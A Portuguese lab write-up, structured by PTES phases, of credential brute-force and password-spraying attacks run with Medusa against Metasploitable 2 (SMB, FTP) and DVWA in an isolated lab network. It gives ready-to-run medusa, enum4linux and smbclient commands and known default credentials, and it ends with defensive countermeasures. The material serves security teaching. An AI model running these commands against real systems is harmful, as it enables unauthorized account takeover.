2. Laboratório Prático (Padrão PTES)
Aviso de laboratório: Todos os testes descritos abaixo são realizados exclusivamente contra alvos autorizados dentro da rede isolada do laboratório (192.168.56.0/24) para fins educacionais de análise de autenticação, enumeração e defesa.

Este laboratório consolida o fluxo completo de ataque automatizado de credenciais com Medusa — com foco principal no cenário corporativo SMB (Metasploitable 2 + smbclient), complementado pelos vetores Web Login (DVWA) e FTP — estruturado nas fases aplicáveis do PTES (Penetration Testing Execution Standard):

1. Pre-engagement Interactions (Escopo e Regras)
Documentar antes de iniciar qualquer tentativa automatizada:

Alvos autorizados:

192.168.56.25 (metasploitable2 — portas 139/445/TCP para SMB e 21/TCP para FTP).

http://192.168.56.30/vulnerabilities/brute/ (web-dvwa — porta 80/TCP).

Restrições operacionais: Proibido direcionar tráfego fora da interface Host-Only; manter concorrência controlada (-t 2 a -t 4) para evitar saturação dos daemons alvo e falsos-positivos por timeout.

Objetivo técnico: Compreender a lógica de tentativa e erro, diferenciar brute force tradicional, password spraying e credential stuffing, validar acessos via smbclient e analisar as limitações técnicas em interfaces web modernas.

2. Intelligence Gathering (Reconhecimento e Enumeração Inicial)
Executar a partir do terminal Zsh no samuelkalilinux para mapear serviços, contas válidas e parâmetros de requisição:

Descoberta de portas e banners (SMB e FTP no metasploitable2):

Bash
ping -c 3 192.168.56.25
nmap -sV -p 21,139,445 192.168.56.25
Enumeração SMB (usuários locais e compartilhamentos expostos):

Bash
enum4linux -U -S 192.168.56.25
smbclient -L //192.168.56.25 -N
Mapeamento do formulário web DVWA (/vulnerabilities/brute/):

Verificar disponibilidade HTTP com curl -I http://192.168.56.30/login.php.

Inspecionar a requisição do formulário Brute Force via DevTools para identificar:

Parâmetros: username, password e Login=Login.

Cookies obrigatórios: PHPSESSID=<VALOR_DA_SESSAO>; security=low.

Indicador de falha: A string "Username and/or password incorrect." retornada no corpo HTML.

3. Threat Modeling & Vulnerability Analysis (Análise de Fraquezas e Security Levels)
Avaliar as vulnerabilidades de controle de acesso identificadas nos alvos:

Cenário Corporativo SMB / FTP (metasploitable2): Ausência de bloqueio progressivo (account lockout), exposição de usernames válidos via enumeração SMB e manutenção de credenciais padrão (msfadmin:msfadmin).

Análise comparativa por Security Level no DVWA (web-dvwa):

Low: Processa requisições via GET sem atraso (delay), sem bloqueio de tentativas e sem token Anti-CSRF, permitindo automação direta pelo Medusa.

Medium: Adiciona atraso intencional (sleep(2)) a cada tentativa inválida e sanitização básica, degradando a taxa de requisições por segundo e exigindo ajuste de timeout.

High: Implementa token Anti-CSRF dinâmico (user_token) renovado a cada resposta HTTP, bloqueando ataques diretos com módulos padrão do Medusa sem automação auxiliar para extrair o token a cada requisição.

4. Exploitation (Execução Controlada com Medusa)
Executar os cenários de ataque utilizando as wordlists controladas em wordlists/:

Cenário Principal — Ataque em Cadeia SMB & Password Spraying (metasploitable2):

Diferente do brute force intensivo contra uma única conta, o password spraying testa poucas senhas comuns em múltiplos usuários válidos (-e ns verifica senha nula e igual ao nome de usuário) para contornar políticas de bloqueio:

Bash
medusa -h 192.168.56.25 \
       -U wordlists/sample-users.txt \
       -P wordlists/sample-passwords.txt \
       -M smbnt \
       -e ns \
       -t 2
Cenário B — Web Login Testing (web-dvwa — Nível Low):

Disparar requisições paralelas contra o formulário web informando o cookie de sessão ativo e o sinal explícito de falha (DENY-SIGNAL):

Bash
medusa -h 192.168.56.30 \
       -U wordlists/sample-users.txt \
       -P wordlists/sample-passwords.txt \
       -M http \
       -m DIR:/vulnerabilities/brute/ \
       -m FORM:"username=&password=&Login=Login" \
       -m DENY-SIGNAL:"Username and/or password incorrect." \
       -m COOKIE:"PHPSESSID=seu_id_de_sessao_aqui; security=low" \
       -t 4
Nota: Substituir seu_id_de_sessao_aqui pelo valor real do cookie PHPSESSID capturado após autenticar no DVWA.

Cenário C — FTP Brute Force (metasploitable2):

Testar combinações de credenciais contra o serviço FTP ajustando a concorrência (-t 4) para manter a estabilidade do daemon:

Bash
medusa -h 192.168.56.25 \
       -U wordlists/sample-users.txt \
       -P wordlists/sample-passwords.txt \
       -M ftp \
       -t 4
5. Post-Exploitation (Validação de Acesso via smbclient e Serviços)
Confirmar manualmente os pares [SUCCESS] reportados pelo Medusa para eliminar qualquer dúvida de falso-positivo e comprovar o acesso efetivo:

Testando o acesso aos compartilhamentos SMB com smbclient:

Bash
smbclient //192.168.56.25/tmp -U msfadmin
Validação na aplicação Web DVWA e FTP:

Autenticar na interface gráfica do DVWA com as credenciais descobertas (admin:password, pablo:letmein, smithy:password) e verificar o nível de privilégio da sessão.

Validar o acesso FTP (ftp 192.168.56.25) utilizando as credenciais obtidas.

6. Reporting (Evidências, Falsos-Positivos, Limitações e Visão Crítica)
Consolidar os registros técnicos, boas práticas operacionais e recomendações defensivas no repositório:

Evidências Coletadas: Registrar os comandos exatos executados, o comportamento de cada serviço, as linhas [SUCCESS] [smbnt], [SUCCESS] [http] e [SUCCESS] [ftp] retornadas pelo Medusa e a listagem de diretórios obtida via smbclient.

Mitigação de Falsos-Positivos no Medusa:

Definir sinais inequívocos de falha (-m DENY-SIGNAL) ou sucesso (-m ALLOW-SIGNAL) em formulários HTTP para evitar que redirecionamentos (HTTP 302) ou mensagens genéricas sejam interpretados incorretamente como login válido.

Controlar o paralelismo (-t) e o tempo de espera entre tentativas para impedir que quedas de conexão (timeouts) ou bloqueios temporários do servidor SMB/FTP gerem resultados inconsistentes.

Exigir sempre a validação manual pós-exploração (smbclient, navegador ou cliente FTP) antes de documentar uma credencial como comprometida.

Limitações Técnicas em Interfaces Web Modernas:

Fluxos modernos protegidos por tokens Anti-CSRF dinâmicos (DVWA High), CAPTCHA, cabeçalhos customizados, rate limiting na camada de aplicação (WAF) ou autenticação federada (OAuth/OIDC) superam os módulos padrão do Medusa, exigindo scripts customizados ou ferramentas de interceptação avançada.

Visão Crítica — Ferramentas Clássicas na Era da IA e do MFA:

Mesmo diante de sistemas baseados em Inteligência Artificial e do Múltiplo Fator de Autenticação (MFA), o domínio de ferramentas clássicas permanece indispensável em auditorias de segurança: infraestruturas internas, serviços legados (como SMB e FTP), contas de serviço sem segundo fator e ambientes corporativos mal segmentados continuam altamente vulneráveis a credenciais fracas e password spraying.

Contramedidas Recomendadas:

Autenticação forte: Eliminar default credentials (msfadmin, admin:password), impor políticas de complexidade/comprimento de senha e habilitar MFA em todos os pontos de acesso possíveis.

Controle de tentativas: Implementar rate limiting, bloqueio progressivo (account lockout / throttling) e monitoramento contínuo de logs de autenticação para detectar padrões de password spraying.

Hardening de serviços e rede: Desativar protocolos em texto claro (FTP), restringir o acesso via firewall ou segmentação de rede e auditar permissões de leitura/escrita em compartilhamentos SMB.